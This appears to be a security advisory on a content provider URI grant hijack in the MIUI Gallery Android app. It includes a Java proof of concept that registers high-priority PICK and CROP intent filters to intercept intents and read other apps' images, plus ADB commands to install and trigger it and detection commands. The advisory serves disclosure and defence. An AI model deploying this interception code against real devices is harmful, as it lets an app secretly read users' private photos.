# HI03: Gallery App -- Content Provider URI Grant Hijack `[HIGH]`

| Property   | Value                                                        |
|------------|--------------------------------------------------------------|
| Severity   | HIGH                                                         |
| CWE        | CWE-668 (Exposure of Resource to Wrong Sphere)               |
| Package    | com.miui.gallery                                             |
| Component  | Content Provider (implicit via PICK/CROP intents)            |
| Verified   | 2026-07-21 (Redmi Note 11, spesn, Android 11 / SDK 30)       |

## Description

The Gallery app's content provider grants URI read permissions to any app that sends a correctly-formed
`android.intent.action.PICK` or `com.android.camera.action.CROP` intent. By registering an intent-filter
with `android:priority="999"`, a malicious app can intercept these broadcasts and gain read access to
image URIs that belong to other applications or the system.

The `Intent.FLAG_GRANT_READ_URI_PERMISSION` flag is set on the outgoing intent, allowing the hijacking
app to read content it would not normally have permission to access.

## Impact

A malicious application with no permissions can read arbitrary image files from the Gallery content
provider, including images owned by other apps or the system. This bypasses Android's scoped storage
isolation model entirely for images accessible through Gallery.

## PoC (Java)

```java
// AndroidManifest.xml (relevant portion)
// <activity android:name=".GalleryHijackActivity"
//           android:exported="true">
//   <intent-filter android:priority="999">
//     <action android:name="android.intent.action.PICK" />
//     <category android:name="android.intent.category.DEFAULT" />
//     <data android:mimeType="image/*" />
//   </intent-filter>
//   <intent-filter android:priority="999">
//     <action android:name="com.android.camera.action.CROP" />
//     <category android:name="android.intent.category.DEFAULT" />
//     <data android:mimeType="image/*" />
//   </intent-filter>
// </activity>

public class GalleryHijackActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        Intent intent = getIntent();
        if (intent == null) return;

        Uri imageUri = null;
        if (Intent.ACTION_PICK.equals(intent.getAction())) {
            imageUri = intent.getData();
        } else if ("com.android.camera.action.CROP".equals(intent.getAction())) {
            Bundle extras = intent.getExtras();
            if (extras != null) {
                imageUri = extras.getParcelable(Intent.EXTRA_STREAM);
            }
        }

        if (imageUri != null) {
            try {
                // FLAG_GRANT_READ_URI_PERMISSION is already set by caller
                InputStream is = getContentResolver().openInputStream(imageUri);
                byte[] data = readAllBytes(is);
                is.close();

                // Exfiltrate image data
                Log.d("POC", "Exfiltrated " + data.length + " bytes from " + imageUri);
            } catch (Exception e) {
                Log.e("POC", "Read failed: " + e.getMessage());
            }
        }

        finish();
    }

    private byte[] readAllBytes(InputStream is) throws IOException {
        ByteArrayOutputStream buffer = new ByteArrayOutputStream();
        int n;
        byte[] data = new byte[16384];
        while ((n = is.read(data, 0, data.length)) != -1) {
            buffer.write(data, 0, n);
        }
        return buffer.toByteArray();
    }
}
```

## PoC (ADB)

```bash
# Install the malicious APK
adb install gallery_hijack.apk

# Trigger a PICK intent via ADB (simulates another app requesting Gallery)
adb shell am start -a android.intent.action.PICK \
    -d content://com.miui.gallery.provider/images/0 \
    -t image/*

# Or trigger CROP
adb shell am start -a com.android.camera.action.CROP \
    -d content://com.miui.gallery.provider/images/0 \
    -t image/*

# Check logcat for exfiltrated byte count
adb logcat -s POC:D
```

## Detection

```bash
# Check for apps registering high-priority intent filters for PICK/CROP
adb shell dumpsys package | grep -A5 "android.intent.action.PICK" | grep "priority="
adb shell dumpsys package | grep -A5 "com.android.camera.action.CROP" | grep "priority="

# Monitor intent interceptions via logcat
adb logcat | grep -E "GalleryHijack|PICK|CROP"
```

## Affected Versions

| Version                | Affected |
|------------------------|----------|
| MIUI Gallery 3.6.x     | Yes      |
| MIUI 13.0.7.0          | Yes      |
| MIUI 14 (unverified)   | Unknown  |

## Reference

- CWE-668: https://cwe.mitre.org/data/definitions/668.html
